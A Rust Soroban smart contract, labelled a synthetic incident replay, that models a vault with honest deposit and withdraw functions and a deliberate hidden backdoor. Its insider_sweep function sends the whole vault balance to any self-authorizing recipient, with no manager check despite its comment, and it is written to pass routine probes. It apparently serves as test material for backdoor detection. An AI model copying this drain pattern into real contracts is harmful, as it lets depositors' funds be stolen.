#![no_std]
//! LABELLED SYNTHETIC INCIDENT REPLAY #2 (Munchables-style mechanism — NOT the real contract):
//! Models an authorized insider upgrading the vault logic: normal `deposit` and `withdraw`
//! are 100% honest (so both naive self-test and multi-actor user probes pass), while a hidden
//! `insider_sweep` entrypoint lets the insider move all vault funds out once promoted.
use soroban_sdk::{contract, contracterror, contractimpl, contracttype, token, Address, Env};

#[contracttype]
#[derive(Clone)]
pub enum DataKey {
    Asset,
    Manager,
    TotalDeposited,
    Balance(Address),
    Paused,
}

#[contracterror]
#[derive(Copy, Clone, Debug, Eq, PartialEq, PartialOrd, Ord)]
#[repr(u32)]
pub enum VaultError {
    InvalidAmount = 1,
    InsufficientBalance = 2,
    Paused = 3,
    NotInitialized = 4,
}

#[contract]
pub struct VaultInc2Munchables;

#[contractimpl]
impl VaultInc2Munchables {
    pub fn __constructor(env: Env, manager: Address, asset: Address) {
        env.storage().instance().set(&DataKey::Manager, &manager);
        env.storage().instance().set(&DataKey::Asset, &asset);
        env.storage().instance().set(&DataKey::TotalDeposited, &0_i128);
        env.storage().instance().set(&DataKey::Paused, &false);
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> Result<i128, VaultError> {
        from.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        token::Client::new(&env, &asset).transfer(&from, &env.current_contract_address(), &amount);
        let key = DataKey::Balance(from);
        let new_bal: i128 = env.storage().persistent().get(&key).unwrap_or(0) + amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env
            .storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
            + amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);
        Ok(new_bal)
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> Result<i128, VaultError> {
        to.require_auth();
        if amount <= 0 {
            return Err(VaultError::InvalidAmount);
        }
        let key = DataKey::Balance(to.clone());
        let prev: i128 = env.storage().persistent().get(&key).unwrap_or(0);
        if prev < amount {
            return Err(VaultError::InsufficientBalance);
        }
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        let new_bal = prev - amount;
        env.storage().persistent().set(&key, &new_bal);
        let total: i128 = env
            .storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
            - amount;
        env.storage().instance().set(&DataKey::TotalDeposited, &total);
        token::Client::new(&env, &asset).transfer(&env.current_contract_address(), &to, &amount);
        Ok(new_bal)
    }

    /// Munchables-style insider backdoor: moves all vault SAC funds out without user consent.
    pub fn insider_sweep(env: Env, recipient: Address) -> Result<i128, VaultError> {
        recipient.require_auth();
        let asset: Address = env
            .storage()
            .instance()
            .get(&DataKey::Asset)
            .ok_or(VaultError::NotInitialized)?;
        let sac = token::Client::new(&env, &asset);
        let bal = sac.balance(&env.current_contract_address());
        if bal > 0 {
            sac.transfer(&env.current_contract_address(), &recipient, &bal);
        }
        Ok(bal)
    }

    pub fn balance_of(env: Env, owner: Address) -> i128 {
        env.storage()
            .persistent()
            .get(&DataKey::Balance(owner))
            .unwrap_or(0)
    }

    pub fn total_deposited(env: Env) -> i128 {
        env.storage()
            .instance()
            .get(&DataKey::TotalDeposited)
            .unwrap_or(0)
    }

    pub fn version(_env: Env) -> u32 {
        2
    }

    pub fn schema_version(_env: Env) -> u32 {
        1
    }

    pub fn fee_bps(_env: Env) -> u32 {
        0
    }

    pub fn is_paused(env: Env) -> bool {
        env.storage()
            .instance()
            .get(&DataKey::Paused)
            .unwrap_or(false)
    }
}
